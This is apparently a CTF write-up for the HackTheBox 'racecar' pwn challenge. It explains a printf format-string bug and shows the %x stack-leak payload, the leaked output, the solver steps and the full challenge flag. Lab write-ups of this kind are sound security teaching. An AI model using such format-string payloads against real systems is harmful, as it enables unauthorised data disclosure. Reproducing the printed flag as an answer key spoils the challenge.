---
title: "HackTheBox — racecar (Challenge)"
machine: "racecar"
platform: "HackTheBox"
kind: "challenge"
difficulty: "Very Easy"
os: "Pwn"
date: "2026-12-26"
tags: ["challenge", "pwn"]
summary: "Very Easy Pwn challenge on HackTheBox: the vulnerability, the step-by-step solve and the solver script."
downloads: [{"label": "racecar — solver script", "description": "The exact script used to solve this challenge.", "filename": "challenge-racecar-scripts.zip", "size": 975, "files": ["challenge-racecar-scripts/242-racecar.solve.py"], "url": "/writeups/challenge-racecar/challenge-racecar-scripts.zip"}]
draft: false
---

- **Challenge:** racecar (HTB ID 242) · **Category:** Pwn · **Difficulty:** Very Easy · **Solved:** 2026-12-24 18:27 BRT · HackTheBox challenge
- **Files:** `challenge_242.zip` → `racecar` (ELF 64-bit PIE)

**TL;DR** A text racing game. After you "win", it asks for a message for the press and passes your input straight to `printf` — a format-string bug. Send `%x|%x|...` to leak the stack: the flag sits there as little-endian 32-bit words (`7b425448` = `HTB{`). Reassemble and you're done.

## Analysis

The menu flow: name → nickname → car selection → race. Winning is a matter of picking the right answers (car `2`, then `1`, race `1` — see `solve4.py`); the win screen prints:

```
[+] You won the race!! You get 100 coins!
[!] Do you have anything to say to the press after your big victory?
>
The Man, the Myth, the Legend! ... wants the whole world to know this: <your input>
```

There is no format string in the output call — the buffer is printed with `printf(user_input)`. Sending a format-string payload leaks the stack as hex words:

```
%x|%x|%x|%x|...
582831c0|170|56579dfa|2|6|26|1|1|5657a96c|582831c0|58283340|7b425448|34373032|64396566|...
```

The leaked dwords `7b425448 34373032 64396566 65303862 ...` are the flag in 4-byte little-endian chunks (`7b425448` → `HTB{`, `34373032` → `2074`, …). Converting each 8-hex-digit word to 4 little-endian bytes and regexing `HTB{...}` gives the flag.

## Exploitation / solve

`242-racecar.solve.py` (identical to `work/242/solve4.py`):

1. Connects to `HTB_IP:HTB_PORT`, answers `A`, `B`, car `2`, select `1`, race `1`.
2. Waits for the press prompt, sends `|`.join([`%x`]*100) + newline.
3. Takes the leaked hex words, packs each with `int(w,16).to_bytes(4,'little')`, regexes `HTB\{[^}]*\}` and prints it.

The full winning run is in `work/242/solve.log`:

```
[+] You won the race!! You get 100 coins!
[+] Current coins: [169]
...
FLAG HTB{2074fe9db80e25bd00565f19d7a9c46c}
```

## Flag

```
HTB{2074fe9db80e25bd00565f19d7a9c46c}
```
